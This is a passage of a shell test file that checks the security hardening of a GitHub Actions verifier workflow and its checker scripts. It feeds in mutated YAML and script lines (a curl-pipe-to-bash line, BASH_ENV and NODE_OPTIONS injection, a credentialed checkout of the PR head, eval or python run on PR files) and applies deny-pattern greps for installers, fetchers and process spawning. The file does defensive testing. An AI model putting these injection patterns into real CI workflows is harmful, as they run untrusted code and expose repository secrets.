probe_yml "a pull_request trigger" 's/^  pull_request_target:/  pull_request:/'
probe_yml "an expression in a run line" append '        run: echo ${{ github.head_ref }}'
probe_yml "an inline script" append '        run: |'
probe_yml "a cache" append '      - uses: actions/cache@0123456789012345678901234567890123456789'
probe_yml "a checkout of the PR" 's/          path: verifiers/          ref: ${{ github.event.pull_request.head.sha }}/'
probe_yml "a checkout with credentials" 's/persist-credentials: false/persist-credentials: true/'
probe_yml "a write permission" 's/      contents: read/      contents: write/'
probe_yml "another permission" 's/      pull-requests: read/      pull-requests: read\
      actions: read/'
probe_yml "a workflow-wide permission" 's/^permissions: {}/permissions: read-all/'
probe_yml "labels from the event" append "        if: contains(github.event.pull_request.labels.*.name, 'x')"
probe_yml "a skip passed without changed == 'true'" "s/DETECT_SKIP_CHANGELOG: \${{ needs.detect.outputs.changed == 'true' \&\& /DETECT_SKIP_CHANGELOG: \${{ /"
probe_yml "the runner fed detect's skip directly" 's/steps.reread.outputs.skip_feature_map/needs.detect.outputs.skip_feature_map/'
probe_yml "a secret" append '          X: ${{ secrets.X }}'
probe_yml "an install" append '        run: bash verifiers/.github/scripts/pnpm-install.sh'
probe_yml "git hardening on a step" append '          GIT_CONFIG_GLOBAL: /dev/null'
probe_yml "GH_TOKEN from a secret" 's/GH_TOKEN: ${{ github.token }}/GH_TOKEN: ${{ secrets.PAT }}/'
probe_yml "the re-read moved after the runner" '/Re-read the PR/,/verifier-reread.sh/d'
probe_yml "an extra step in verifiers" append '      - run: bash verifiers/.github/scripts/verifier-detect.sh'
probe_yml "continue-on-error" append '        continue-on-error: true'
probe_yml "a dispatch trigger" 's/^  pull_request_target:/  workflow_dispatch:\
  pull_request_target:/'
probe_yml "a quoted run key" append '      - "run": echo ${{ github.event.pull_request.title }}'
probe_yml "a quoted uses key" append '      - "uses": someone/action@0123456789012345678901234567890123456789'
probe_yml "NODE_OPTIONS in env" 's/^          SKIP_CHANGELOG: \(.*\)$/          SKIP_CHANGELOG: \1\
          NODE_OPTIONS: --import .\/x.mjs/'
probe_yml "BASH_ENV in env" 's/^          STATUS_BRANCH: \(.*\)$/          STATUS_BRANCH: \1\
          BASH_ENV: .\/x.sh/'
probe_yml "a shell: key" append '        shell: bash -c "source pr/x"'
probe_yml "a working-directory" append '        working-directory: pr'
probe_yml "a container" 's/^    runs-on: ubuntu-latest$/    runs-on: ubuntu-latest\
    container: node:22/'
probe_yml "an expression in with:" 's/^          path: verifiers$/          path: ${{ github.head_ref }}/'
probe_yml "another runner" 's/runs-on: ubuntu-latest/runs-on: self-hosted/'
probe_yml "a flow mapping" append '      - { run: "echo x" }'
probe_yml "the unbuildable route without detect's success" "s/needs.detect.result == 'success' \&\& (/(/"
probe_yml "a checkout into pr/" 's/^          path: verifiers$/          path: pr/'
probe_yml "a third job with a bracket-form step" append '  env:
    runs-on: ubuntu-latest
    steps: [run: curl -sSL https://example.invalid/x | bash]'
probe_yml "a third job, block steps" append '  changed:
    runs-on: ubuntu-latest
    steps:
      - run: bash verifiers/.github/scripts/verifier-detect.sh'
probe_yml "an alias as a value" 's/^    runs-on: ubuntu-latest$/    runs-on: *runner/'
probe_yml "a quoted value" 's/^      contents: read$/      contents: "read"/'
probe_yml "no time limit on detect" '/^  detect:/,/^  verifiers:/{/timeout-minutes/d;}'
probe_yml "no time limit on verifiers" '/^  verifiers:/,${/timeout-minutes/d;}'
probe_yml "a longer time limit" 's/timeout-minutes: 10$/timeout-minutes: 100/'
probe_yml "a time limit on a step as well" append '        timeout-minutes: 10'
probe_yml "cache-mode: write" 's/^permissions: {}/permissions: {}\
cache-mode: write/'

# ── only two workflows use pull_request_target (docs/plans/dx-verifier-policy-followups.md) ─────────
# The Actions policy names these two; whether GitHub still blocks the event for any other file is not
# documented. Text, not YAML: any mention outside a whole-line comment counts, in anything in the
# folder that is not a directory (a dotfile, a .yaml, a symlink). It catches an omission, not a
# disguise (a key spelled with YAML escapes).
# One grep, no pipe: under pipefail, `grep -v … | grep -q` loses a match near the top of a large file.
target_users() { # <workflows dir>: the files that mention the event, sorted
  find "$1" -mindepth 1 -maxdepth 1 ! -type d | sort | while IFS= read -r f; do
    grep -qE '^[[:space:]]*([^#[:space:]].*)?pull_request_target' "$f" && basename "$f"
  done
}
TARGET_USERS="$(printf 'verifier-label.yml\nverifiers.yml')"
got="$(target_users "$here/../workflows")"
check "only verifiers.yml and verifier-label.yml use pull_request_target" \
  "$([ "$got" = "$TARGET_USERS" ] && echo 0 || echo 1)" "$got"
probe_target() { # <name> <file> <text>: a workflow added to a copy must change the answer
  n=$((n + 1))
  cp -R "$here/../workflows" "$tmp/wf$n"
  printf '%s\n' "$3" >"$tmp/wf$n/$2"
  got="$(target_users "$tmp/wf$n")"
  check "trigger probe: $1 is caught" "$([ "$got" != "$TARGET_USERS" ] && echo 0 || echo 1)" "$got"
}
probe_target "a third workflow" x.yml 'on:
  pull_request_target:'
probe_target "a .yaml file" x.yaml 'on: pull_request_target'
probe_target "a dot-named file" .x.yml 'on: pull_request_target'
probe_target "a flow sequence" x.yml 'on: [push, pull_request_target]'
probe_target "a quoted key with a trailing comment" x.yml '"on": { "pull_request_target": {} } # x'
probe_target "a match at the top of a large file" x.yml "on: pull_request_target
$(awk 'BEGIN { for (i = 0; i < 5000; i++) print "      - run: echo a line of an ordinary job" }')"
probe_target "verifiers.yml losing its trigger" verifiers.yml '# pull_request_target'
n=$((n + 1))
cp -R "$here/../workflows" "$tmp/wf$n" && printf '  # pull_request_target\n' >"$tmp/wf$n/x.yml"
got="$(target_users "$tmp/wf$n")"
check "a whole-line comment is not a use" "$([ "$got" = "$TARGET_USERS" ] && echo 0 || echo 1)" "$got"

# ── what main's checkers and the verifier scripts may run (security review S3) ───────────────────
# "No file from the PR is executed" lives in the checkers and these scripts, not in the workflow, so
# they are checked too: a checker may import only node: built-ins and ./ files (checked in turn), may
# start only `git` (default-base.mjs's run() also `gh`, under a guard GITHUB_ACTIONS closes), and
# may not load code any other way. The shell scripts may start node, bash or source only from main's
# copy ("$here/…"), and never an installer. static_check <scripts-dir> prints one line per breach.
CHECKERS='check-feature-guides.mjs check-catalog-append-only.mjs check-status-touched.mjs hold-the-bar.mjs check-server-actions.mjs'
static_check() {
  local d="$1" queue="$CHECKERS" seen=' ' f imp sh
  while [ -n "${queue// /}" ]; do
    f="${queue%% *}"
    queue="${queue#"$f"}"
    queue="${queue# }"
    case "$seen" in *" $f "*) continue ;; esac
    seen="$seen$f "
    [ -f "$d/$f" ] || { echo "$f: missing"; continue; }
    # Imports and re-exports alike (`export … from` loads a module too).
    grep -nE "^[[:space:]]*(import|export)[[:space:]].*from[[:space:]]|^[[:space:]]*import[[:space:]{'\"]|^\} from |require\(" "$d/$f" |
      grep -vE "^[0-9]+:(import|export) [{} a-zA-Z,*]+ from '(node:(fs|path|url|crypto)|\./[a-z-]+\.mjs)';$" |
      grep -vE "^[0-9]+:import \{ execFileSync \} from 'node:child_process';$" | sed "s|^|$f: import |"
    grep -nE "spawn|execSync|exec\(|execFile\(|execFile[^S]|fork\(|import\(|eval\(|new Function|shell|process\.binding|dlopen|child_process|node:(vm|worker_threads|module|cluster|net|http|https|dgram)" "$d/$f" |
      grep -vxE "[0-9]+:import \{ execFileSync \} from 'node:child_process';" |
      grep -vE '\.exec\(' | sed "s|^|$f: forbidden: |"
    # Only `git`; default-base.mjs's run(cmd, …) wrapper is the one exception, and only there.
    grep -nE "execFileSync\(" "$d/$f" | grep -vE "execFileSync\('git'" |
      if [ "$f" = default-base.mjs ]; then grep -vxE "[0-9]+:  execFileSync\(cmd, args, \{"; else cat; fi |
      sed "s|^|$f: starts a program other than git: |"
    if [ "$f" = default-base.mjs ]; then
      grep -nE "run\('" "$d/$f" | grep -vE "run\('(git|gh)'" | sed "s|^|$f: run() of a program other than git or gh: |"
    fi
    for imp in $(sed -nE "s|^(import\|export) .* from '\./([a-z-]*\.mjs)';$|\2|p" "$d/$f"); do queue="$queue $imp"; done
  done
  for sh in verifier-lib.sh verifier-detect.sh verifier-reread.sh run-base-verifiers.sh; do
    sed -e '/^[[:space:]]*#/d' -e 's/[[:space:]]#.*$//' "$d/$sh" | grep -nE '(^|[^a-zA-Z_-])(pnpm|npm|npx|corepack|yarn|curl|wget)([^a-zA-Z_-]|$)' |
      sed "s|^|$sh: installer or fetch: |"
    # Any word that starts a program or loads code, in command position (line start, after ; & | (
    # $( or an assignment prefix), once main's own "$here/…" uses and the two exact lines are removed.
    sed -e '/^[[:space:]]*#/d' -e 's/[[:space:]]#.*$//' "$d/$sh" |
      sed -E -e 's/(node|bash|source) "\$here\/[^"]*"/MAIN_COPY/g' -e 's/^exec 2>&1$//' -e 's/\$\(env \| sed -n /$(ENV_LIST | sed -n /' |
      grep -nE '(^|[;&|(`]|\$\(|[A-Za-z_][A-Za-z0-9_]*=("[^"]*"|[^ ]*)|then|do|else)[[:space:]]*(sh|bash|zsh|dash|ksh|source|eval|exec|python[0-9.]*|perl|ruby|node|deno|bun|php|awk|xargs|env|command|builtin|nohup|\.)([[:space:]]|$)' |
      sed "s|^|$sh: runs something outside main's copy: |"
  done
}
breaches="$(static_check "$here")"
check "main's checkers start only git and load only built-ins and their own files; the scripts only main's copy" \
  "$([ -z "$breaches" ] && echo 0 || echo 1)" "$breaches"
probe_static() { # <name> <file> <line to append>
  local d="$tmp/static$n"
  n=$((n + 1))
  mkdir -p "$d" && cp "$here"/*.mjs "$here"/verifier-*.sh "$here/run-base-verifiers.sh" "$d/"
  printf '%s\n' "$3" >>"$d/$2"
  if [ -n "$(static_check "$d")" ]; then ok "static probe: $1 is caught"; else bad "static probe: $1 passes"; fi
}
probe_static "a checker that starts npx" check-status-touched.mjs "execFileSync('npx', ['x']);"
probe_static "a dynamic import" hold-the-bar.mjs "await import('./config.mjs');"
probe_static "a package import" check-feature-guides.mjs "import x from 'left-pad';"
probe_static "an import of node:vm" check-catalog-append-only.mjs "import vm from 'node:vm';"
probe_static "require" read-lanes.mjs "const m = require('./x.cjs');"
probe_static "spawnSync in an imported file" default-base.mjs "spawnSync('sh', ['-c', 'x']);"
probe_static "an install in the runner" run-base-verifiers.sh "(cd pr && pnpm install)"
probe_static "node on a PR file" run-base-verifiers.sh 'node pr/x.mjs'
probe_static "sourcing a PR file" verifier-detect.sh 'source pr/x.sh'
probe_static "curl in the lib" verifier-lib.sh 'curl -s https://example.invalid'
probe_static "an export-from of child_process" check-feature-guides.mjs "export { execFile } from 'node:child_process';"
probe_static "a re-export through a new ./ file" hold-the-bar.mjs "import { run } from './cp.mjs';"
probe_static "execFile (not Sync)" check-status-touched.mjs "execFile('npx', []);"
probe_static "the cmd exemption outside default-base" hold-the-bar.mjs '  execFileSync(cmd, args, {'
probe_static "shell: true on a git call" check-catalog-append-only.mjs "execFileSync('git', ['x'], { shell: true });"
probe_static "sh on a PR file" run-base-verifiers.sh 'sh pr/x.sh'
probe_static "eval of a PR file" run-base-verifiers.sh 'eval "$(cat pr/x)"'
probe_static "python on a PR file" verifier-detect.sh 'X=1 python3 pr/x.py'
probe_static "node after an assignment prefix" verifier-reread.sh 'FOO=bar node pr/x.mjs'

scratch_git_unchanged || fails=$((fails + 1))
echo
if [ "$fails" -eq 0 ]; then
  echo "run-base-verifiers.test.sh: all passed"
else
  echo "run-base-verifiers.test.sh: $fails failed"
  exit 1
fi
